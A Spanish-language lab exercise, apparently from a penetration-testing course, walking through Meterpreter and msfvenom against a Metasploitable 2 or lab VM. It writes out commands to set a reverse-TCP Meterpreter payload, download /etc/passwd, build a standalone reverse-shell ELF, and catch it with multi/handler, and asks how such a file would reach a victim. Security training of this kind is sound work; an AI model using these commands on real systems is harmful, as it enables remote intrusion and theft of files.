# 🏋️ Ejercicio 03: Meterpreter y msfvenom

**Tiempo:** 60 min · **Blanco:** Metasploitable 2 o una VM Windows de laboratorio

---

## 🎯 Objetivo

Usar Meterpreter y generar un payload con msfvenom.

## Paso 1: Consigue una Meterpreter

En un exploit que lo admita, usa un payload Meterpreter:

```
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LHOST 192.168.56.1
exploit
```

## Paso 2: Explora con Meterpreter

```
sysinfo
getuid
pwd
ls
ps
```

**Responde:**
- ¿Qué sistema y usuario reporta? ¿Qué procesos ves?

## Paso 3: Transferir archivos

```
download /etc/passwd
upload /tmp/nota.txt /tmp/nota.txt
```

**Responde:**
- ¿Pudiste descargar y subir archivos?

## Paso 4: msfvenom

Genera un payload independiente:

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f elf -o /tmp/shell.elf
```

## Paso 5: multi/handler

```
use exploit/multi/handler
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.56.1
set LPORT 4444
exploit -j
```

Ejecuta `/tmp/shell.elf` en la VM de laboratorio (simulando la entrega).

**Responde:**
- ¿Llegó la sesión al handler? ¿Qué pasos reales entregarían ese archivo a una víctima?

---

## ✅ Al terminar

- [ ] Usé comandos de Meterpreter
- [ ] Transferí archivos
- [ ] Generé un payload con msfvenom y lo recibí con multi/handler

[← Explotar](02-explotar-metasploitable.md) · [Siguiente: Auxiliares →](04-auxiliares.md)